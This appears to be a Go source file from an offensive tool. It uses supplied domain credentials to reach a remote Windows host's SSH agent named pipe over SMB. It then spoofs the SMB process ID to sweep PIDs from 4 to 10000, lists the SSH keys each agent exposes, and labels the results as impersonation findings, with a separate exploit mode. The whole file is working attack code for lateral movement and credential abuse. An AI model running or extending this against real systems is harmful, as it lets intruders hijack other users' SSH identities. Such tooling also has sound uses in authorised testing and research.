package main

import (
	"context"
	"errors"
	"fmt"
	"net"
	"sort"
	"strings"
	"time"

	smb "github.com/TheManticoreProject/Manticore/network/smb/smb_v20/client"
	"golang.org/x/crypto/ssh"
	"golang.org/x/crypto/ssh/agent"
)

type accessibleUser struct {
	Name        string   `json:"user"`
	PID         uint32   `json:"pid"`
	Fingerprint string   `json:"fingerprint"`
	PublicKey   string   `json:"public_key"`
	PIDs        []uint32 `json:"pids,omitempty"`
	Comments    []string `json:"comments,omitempty"`
	LoginHints  []string `json:"login_hints,omitempty"`
}

const unknownUser = "Unkown User"
const scanBatchSize uint64 = 250

func accessibleUserName(user accessibleUser) string {
	if user.Name == "" || user.Name == user.Fingerprint || strings.HasPrefix(user.Name, "SHA256:") {
		return unknownUser
	}
	return displayIdentity(user.Name)
}

func impersonationResult(pid uint32, users []accessibleUser) string {
	keys := uniqueFindings(users)
	return fmt.Sprintf("PID %d exposes %d SSH %s", pid, len(keys), plural(len(keys), "key", "keys"))
}

func duplicateKeysResult(pid uint32, count int) string {
	if count == 1 {
		return fmt.Sprintf("PID %d exposes an already identified key", pid)
	}
	return fmt.Sprintf("PID %d exposes %d already identified keys", pid, count)
}

func nextPIDBatch(req request, update scanUpdate) (string, bool) {
	if update.Done >= update.Total || update.Total != uint64(len(req.PIDs)) || update.Done%scanBatchSize != 0 {
		return "", false
	}
	count := update.Total - update.Done
	if count > scanBatchSize {
		count = scanBatchSize
	}
	return pidSelectionLabel(req.PIDs[update.Done : update.Done+count]), true
}

func printReview(req request) {
	if req.FindSSHKeys {
		statusf("# Reviewing %s as %s for accessible SSH keys\n", displayHost(req.Host), displayIdentity(req.Domain+`\`+req.Username))
		return
	}
	printTargetHeader("Reviewing", req)
}

func printTargetHeader(action string, req request) {
	statusf("# %s %s as %s for %s named pipe\n", action, displayHost(req.Host), displayIdentity(req.Domain+`\`+req.Username), pipeName)
}

func configureAnalysis(req *request, exploit bool, selection string, provided map[string]bool) error {
	if exploit {
		if provided["find-ssh-keys"] {
			return fmt.Errorf("--find-ssh-keys is only available with analyze")
		}
		return nil
	}
	if provided["pids"] && !req.FindSSHKeys {
		return fmt.Errorf("--pids requires --find-ssh-keys when using analyze")
	}
	if !req.FindSSHKeys {
		return nil
	}
	if !provided["pids"] {
		req.PIDs = steppedPIDs(4, 10000, 4)
		return nil
	}
	var err error
	req.PIDs, err = parsePIDs(selection)
	return err
}

func configureExploitPIDs(req *request, value string) error {
	var err error
	req.PIDs, err = parsePIDs(value)
	if err != nil {
		return err
	}
	req.PID = req.PIDs[0]
	return nil
}

func agentCommentUser(comment string) string {
	name := strings.TrimSpace(comment)
	if at := strings.LastIndex(name, "@"); at > 0 {
		name = name[:at]
	}
	return strings.TrimSpace(name)
}

func pidIdentities(c *smb.Client, pid uint32) ([]accessibleUser, error) {
	c.ProcessID = pid
	handle, err := openAgent(c)
	if err != nil {
		return nil, err
	}
	defer c.CloseFile(handle)
	keys, err := agent.NewClient(&pipeStream{client: c, handle: handle}).List()
	if err != nil {
		return nil, err
	}
	return agentIdentities(keys, pid)
}

func agentIdentities(keys []*agent.Key, pid uint32) ([]accessibleUser, error) {
	users := make([]accessibleUser, 0, len(keys))
	for _, key := range keys {
		public, err := ssh.ParsePublicKey(key.Blob)
		if err != nil {
			return nil, err
		}
		name := agentCommentUser(key.Comment)
		if name == "" {
			name = ssh.FingerprintSHA256(public)
		}
		users = append(users, accessibleUser{
			Name: displayIdentity(name), PID: pid,
			Fingerprint: ssh.FingerprintSHA256(public),
			PublicKey:   strings.TrimSpace(string(ssh.MarshalAuthorizedKey(public))),
			PIDs:        []uint32{pid}, Comments: nonemptyStrings(key.Comment),
			LoginHints: nonemptyStrings(loginHint(key.Comment)),
		})
	}
	return users, nil
}

type scanUpdate struct {
	Done, Total uint64
	PID         uint32
	Users       []accessibleUser
	Found       []accessibleUser
	KnownKeys   int
}

func sortedUsers(byFingerprint map[string]accessibleUser) []accessibleUser {
	users := make([]accessibleUser, 0, len(byFingerprint))
	for _, u := range byFingerprint {
		users = append(users, u)
	}
	sort.Slice(users, func(i, j int) bool {
		left, right := strings.ToLower(users[i].Name), strings.ToLower(users[j].Name)
		if left != right {
			return left < right
		}
		return users[i].Fingerprint < users[j].Fingerprint
	})
	return users
}

func scanUsers(req request, client *smb.Client, progress func(scanUpdate)) ([]accessibleUser, error) {
	return scanSelectedPIDs(req.PIDs, func(pid uint32) ([]accessibleUser, error) {
		return pidIdentities(client, pid)
	}, progress)
}

func scanPIDRange(start, end uint32, lookup func(uint32) ([]accessibleUser, error), progress func(scanUpdate)) ([]accessibleUser, error) {
	return scanSelectedPIDs(steppedPIDs(start, end, 4), lookup, progress)
}

func scanSelectedPIDs(pids []uint32, lookup func(uint32) ([]accessibleUser, error), progress func(scanUpdate)) ([]accessibleUser, error) {
	byFingerprint := map[string]accessibleUser{}
	update := scanUpdate{Total: uint64(len(pids))}
	emit := func(found []accessibleUser, knownKeys int) {
		update.Users = sortedUsers(byFingerprint)
		update.Found = found
		update.KnownKeys = knownKeys
		progress(update)
	}
	emit(nil, 0)
	lastReport := time.Now()
	var scanErr error
	for _, pid := range pids {
		found, err := lookup(pid)
		update.PID = pid
		var networkError net.Error
		if errors.Is(err, context.Canceled) || errors.Is(err, context.DeadlineExceeded) || errors.As(err, &networkError) || (len(pids) == 1 && err != nil) {
			scanErr = err
			emit(nil, 0)
			break
		}
		update.Done++
		changed := false
		knownKeys := 0
		seenInPID := map[string]bool{}
		for _, u := range found {
			if !seenInPID[u.Fingerprint] {
				if _, known := byFingerprint[u.Fingerprint]; known {
					knownKeys++
				} else {
					changed = true
				}
				seenInPID[u.Fingerprint] = true
			}
			mergeFinding(byFingerprint, u)
		}
		if len(found) != 0 || time.Since(lastReport) >= 5*time.Second || update.Done%scanBatchSize == 0 || update.Done == update.Total {
			if changed {
				emit(found, knownKeys)
			} else {
				emit(nil, knownKeys)
			}
			lastReport = time.Now()
		}
	}
	return sortedUsers(byFingerprint), scanErr
}
